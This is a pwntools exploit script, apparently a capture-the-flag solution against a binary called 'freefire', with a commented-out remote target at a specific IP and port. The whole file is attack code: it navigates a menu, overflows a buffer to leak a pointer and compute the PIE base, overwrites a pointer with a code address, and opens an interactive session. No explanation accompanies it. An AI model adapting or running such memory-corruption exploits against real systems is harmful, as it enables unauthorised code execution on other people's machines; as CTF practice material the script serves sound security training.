from pwn import *

p = process('./freefire')
# p = remote('62.171.183.36', 30013)

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'0')
p.sendlineafter(b'> ', b'9')

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'0')
p.sendlineafter(b'> ', b'0')

p.sendlineafter(b'> ', b'5')
p.sendlineafter(b'> ', b'9')

p.sendlineafter(b'> ', b'4')
p.sendafter(b'> ', b'A' * 0x50)

p.sendlineafter(b'> ', b'4')
p.recvuntil(b'A' * 0x50)
leak_pie = u64(p.recv(6) + b'\x00\x00')
pie = leak_pie - 0x47c0
log.success(f'PIE : {hex(pie)}')
p.sendafter(b'> ', b'A' * 0x50 + p64(pie + 0x47b8))

p.sendlineafter(b'> ', b'4')
p.sendafter(b'> ', p64(pie + 0x13fe))

p.sendlineafter(b'> ', b'5')
p.sendlineafter(b'> ', b'0')

p.sendlineafter(b'> ', b'5')
p.sendlineafter(b'> ', b'9')

# p.sendlineafter(b'> ', b'6')

p.interactive()